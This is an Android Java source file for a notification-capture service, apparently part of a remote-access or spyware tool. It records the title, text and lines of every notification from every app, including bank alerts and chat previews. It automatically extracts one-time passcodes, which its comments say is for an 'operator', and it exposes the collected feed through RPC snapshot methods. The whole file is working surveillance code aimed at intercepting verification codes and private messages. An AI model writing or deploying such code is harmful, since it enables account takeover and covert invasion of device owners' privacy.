package com.zaka.nexus.capture;

import android.app.Notification;
import android.os.Build;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import com.zaka.nexus.util.U;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayDeque;

/**
 * Notification capture.
 *
 * A notification listener is the single highest-value surface on a modern
 * Android device: it is where one-time codes, bank alerts, chat previews and
 * delivery updates all arrive, already decrypted by the receiving app. This
 * service keeps a bounded in-memory ring of what arrives and exposes it over
 * RPC.
 *
 * Design notes:
 *
 *  - Nothing is written to disk. The ring is bounded and dies with the
 *    process, which is both a privacy property and a memory guarantee.
 *
 *  - Text is extracted defensively. Notification extras are a Bundle whose
 *    shape varies wildly between API levels and between apps that build
 *    notifications by hand; every read is guarded.
 *
 *  - OTPs are detected and flagged. An operator scrolling a raw feed for a
 *    six-digit code is the common case, so it is pre-solved.
 */
public class NotifListener extends NotificationListenerService {

    public static final int CAP = 400;

    private static final ArrayDeque<JSONObject> RING = new ArrayDeque<>(CAP);

    private static volatile boolean connected;
    private static volatile long total;

    /** Six digits, not part of a longer number: the shape of a one-time code. */
    private static final java.util.regex.Pattern OTP =
            java.util.regex.Pattern.compile("(?<!\\d)(\\d{4,8})(?!\\d)");

    public static boolean isConnected() {
        return connected;
    }

    public static long total() {
        return total;
    }

    @Override
    public void onListenerConnected() {
        super.onListenerConnected();
        connected = true;
        U.d("notif", "listener connected");
        try {
            StatusBarNotification[] active = getActiveNotifications();
            if (active != null) {
                // Seed with what is already on screen so a late connect is not
                // blind to the notification that prompted it.
                int start = Math.max(0, active.length - 40);
                for (int i = start; i < active.length; i++) {
                    record(active[i], true);
                }
            }
        } catch (Throwable t) {
            U.w("notif", "seed: " + t.getMessage());
        }
    }

    @Override
    public void onListenerDisconnected() {
        connected = false;
        U.d("notif", "listener disconnected");
        super.onListenerDisconnected();
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        record(sbn, false);
    }

    @Override
    public void onNotificationRemoved(StatusBarNotification sbn) {
        if (sbn == null) return;
        try {
            JSONObject o = new JSONObject();
            o.put("ts", System.currentTimeMillis());
            o.put("kind", "removed");
            o.put("pkg", sbn.getPackageName());
            o.put("key", String.valueOf(sbn.getKey()));
            push(o);
        } catch (Throwable ignored) {
        }
    }

    /* ------------------------------------------------------------------ */
    /* extraction                                                          */
    /* ------------------------------------------------------------------ */

    private static void record(StatusBarNotification sbn, boolean seed) {
        if (sbn == null) return;
        try {
            Notification n = sbn.getNotification();
            if (n == null) return;

            JSONObject o = new JSONObject();
            o.put("ts", System.currentTimeMillis());
            o.put("kind", "posted");
            o.put("seed", seed);
            o.put("pkg", sbn.getPackageName());
            o.put("key", String.valueOf(sbn.getKey()));
            o.put("id", sbn.getId());
            o.put("postTime", sbn.getPostTime());

            if (Build.VERSION.SDK_INT >= 24 && sbn.getUser() != null) {
                // getIdentifier() is @SystemApi; the string form is public.
                o.put("user", String.valueOf(sbn.getUser()));
            }
            if (Build.VERSION.SDK_INT >= 29) {
                o.put("group", n.getGroup() == null ? "" : n.getGroup());
                o.put("category", n.category == null ? "" : n.category);
            }

            Bundle ex = n.extras;
            if (ex != null) {
                String title = str(ex.getCharSequence(Notification.EXTRA_TITLE));
                String text = str(ex.getCharSequence(Notification.EXTRA_TEXT));
                String big = str(ex.getCharSequence(Notification.EXTRA_BIG_TEXT));
                String sub = str(ex.getCharSequence(Notification.EXTRA_SUB_TEXT));
                String info = str(ex.getCharSequence(Notification.EXTRA_INFO_TEXT));

                o.put("title", title);
                o.put("text", text);
                o.put("big", big);
                o.put("sub", sub);
                o.put("info", info);

                // Ticker and progress are cheap and often carry the payload
                // when the builder used a custom RemoteViews.
                if (Build.VERSION.SDK_INT >= 21) {
                    o.put("progress", ex.getInt(Notification.EXTRA_PROGRESS, -1));
                    o.put("progressMax", ex.getInt(Notification.EXTRA_PROGRESS_MAX, -1));
                }

                CharSequence[] lines = ex.getCharSequenceArray(Notification.EXTRA_TEXT_LINES);
                if (lines != null && lines.length > 0) {
                    JSONArray arr = new JSONArray();
                    for (CharSequence cs : lines) {
                        if (cs != null) arr.put(cs.toString());
                    }
                    o.put("lines", arr);
                }

                // One-time codes: flagged so the operator does not have to
                // pattern-match the whole feed by eye.
                String otp = findOtp(title, text, big);
                if (otp != null) o.put("otp", otp);
            }

            push(o);
        } catch (Throwable t) {
            U.w("notif", "record: " + t.getMessage());
        }
    }

    private static String findOtp(String... parts) {
        for (String p : parts) {
            if (p == null || p.isEmpty()) continue;
            // Only treat it as an OTP when the text also talks like one.
            String low = p.toLowerCase();
            if (!(low.contains("code") || low.contains("otp") || low.contains("password")
                    || low.contains("verify") || low.contains("verification")
                    || low.contains("pin") || low.contains("码") || low.contains("验证"))) {
                continue;
            }
            java.util.regex.Matcher m = OTP.matcher(p);
            if (m.find()) return m.group(1);
        }
        return null;
    }

    private static String str(CharSequence cs) {
        return cs == null ? "" : cs.toString();
    }

    private static synchronized void push(JSONObject o) {
        RING.addFirst(o);
        while (RING.size() > CAP) RING.removeLast();
        total++;
    }

    /* ------------------------------------------------------------------ */
    /* read surface                                                        */
    /* ------------------------------------------------------------------ */

    public static synchronized JSONArray snapshot(int limit) {
        int n = Math.min(limit <= 0 ? 100 : limit, RING.size());
        JSONArray arr = new JSONArray();
        int i = 0;
        for (JSONObject o : RING) {
            if (i++ >= n) break;
            arr.put(o);
        }
        return arr;
    }

    public static synchronized JSONArray snapshotPackage(String pkg, int limit) {
        int n = limit <= 0 ? 100 : limit;
        JSONArray arr = new JSONArray();
        for (JSONObject o : RING) {
            if (arr.length() >= n) break;
            if (pkg.equals(o.optString("pkg"))) arr.put(o);
        }
        return arr;
    }

    public static synchronized int clear() {
        int n = RING.size();
        RING.clear();
        return n;
    }
}
